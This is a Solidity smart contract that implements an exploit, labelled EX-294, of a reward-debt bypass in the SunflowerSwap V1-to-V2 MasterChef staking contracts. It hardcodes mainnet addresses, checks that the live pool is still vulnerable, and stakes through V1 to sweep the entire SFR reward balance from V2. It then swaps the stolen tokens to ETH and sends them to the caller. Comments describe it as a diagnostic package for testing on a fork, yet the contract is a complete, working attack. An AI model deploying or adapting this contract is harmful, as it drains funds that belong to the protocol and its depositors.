// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}
interface IUniswapV2Router {
    function swapExactETHForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external payable returns (uint256[] memory amounts);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory amounts);
}
interface ISunflowerV1 {
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function userInfo(uint256 pid, address user) external view returns (uint256 amount, uint256 rewardDebt);
}
interface ISunflowerV2 {
    function deposit(uint256 pid, uint256 amount) external;
    function emergencyWithdraw(uint256 pid) external;
    function massUpdatePools() external;
    function poolInfo(uint256 pid) external view returns (address, uint256, uint256, uint256, bool, uint256);
    function getAmountV1(address account) external view returns (uint256);
}

/// @notice Self-contained reproduction of the EX-294 SunflowerSwap V1->V2 reward-debt bypass.
/// @dev NO-GO diagnostic package: live bots already sweep the MasterChef SFR balance every ~41-125 blocks.
///      This contract is kept atomic so the path can be tested on a fork without multi-tx race exposure.
contract SunflowerSweeper {
    address constant V2 = 0x8E678b655A6b6e7f31747557a6a90A529B67A990;
    address constant V1 = 0x85FfB40D73759E7268C1ddE27E02AdC53BeE6873;
    address constant SFR = 0x8ab98C28295Ea3BD2DB6aC8b3CA57A625C054BD1;
    address constant PCC = 0xed6b0dC3AA8dE5908aB857a70Cb2Ff657d9b6C5d;
    address constant ROUTER = 0xB9Ae860bAf9D2708F616c226A13303C5abA5c513;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    receive() external payable {}

    /// @param minEthBack minimum ETH that must be returned from the round-trip swaps (slippage guard)
    /// @return sfrSwept SFR swept from the V2 MasterChef
    /// @return ethBack ETH returned to msg.sender from selling PCC principal and swept SFR
    function run(uint256 minEthBack) external payable returns (uint256 sfrSwept, uint256 ethBack) {
        require(msg.value > 0, "no ETH sent");
        // Preflight live vulnerability gate checks
        (address lp3, uint256 ap3,, , bool lock3,) = ISunflowerV2(V2).poolInfo(3);
        require(lp3 == PCC, "pool3 lpToken changed");
        require(ap3 == 2000, "pool3 allocPoint changed");
        require(lock3, "pool3 lock changed (expected true)");
        (uint256 stakedBefore,) = ISunflowerV1(V1).userInfo(3, address(this));
        require(stakedBefore == 0, "sweeper already has V1 stake");

        // 1. Acquire PCC with the supplied ETH
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WETH;
        pathBuy[1] = PCC;
        uint256[] memory bought = IUniswapV2Router(ROUTER).swapExactETHForTokens{value: msg.value}(
            0, pathBuy, address(this), block.timestamp
        );
        uint256 pccAmt = bought[1];
        require(pccAmt > 0, "no PCC bought");

        // 2. Stake PCC in V1 pool 3 -> dynamic getAmountV1() > 0 with V2 rewardDebt == 0
        IERC20(PCC).approve(V1, type(uint256).max);
        ISunflowerV1(V1).deposit(3, pccAmt);
        require(ISunflowerV2(V2).getAmountV1(address(this)) == pccAmt, "V1 stake not visible to V2");

        // 3. Mint all pending emissions to the V2 MasterChef, reset rewardDebt via emergencyWithdraw,
        //    then sweep the entire MasterChef SFR balance with deposit(3, 0).
        ISunflowerV2(V2).massUpdatePools();
        ISunflowerV2(V2).emergencyWithdraw(3);
        ISunflowerV2(V2).deposit(3, 0);
        sfrSwept = IERC20(SFR).balanceOf(address(this));
        require(sfrSwept > 0, "no SFR swept (another actor swept first or zero accrual)");

        // 4. Recover the V1 PCC principal and exit both legs to ETH
        ISunflowerV1(V1).withdraw(3, pccAmt);
        IERC20(PCC).approve(ROUTER, type(uint256).max);
        IERC20(SFR).approve(ROUTER, type(uint256).max);

        address[] memory pathPcc = new address[](2);
        pathPcc[0] = PCC;
        pathPcc[1] = WETH;
        IUniswapV2Router(ROUTER).swapExactTokensForETH(pccAmt, 0, pathPcc, address(this), block.timestamp);

        address[] memory pathSfr = new address[](2);
        pathSfr[0] = SFR;
        pathSfr[1] = WETH;
        IUniswapV2Router(ROUTER).swapExactTokensForETH(sfrSwept, 0, pathSfr, address(this), block.timestamp);

        ethBack = address(this).balance;
        require(ethBack >= minEthBack, "ETH back below minEthBack");
        (bool ok,) = payable(msg.sender).call{value: ethBack}("");
        require(ok, "ETH return failed");
    }
}
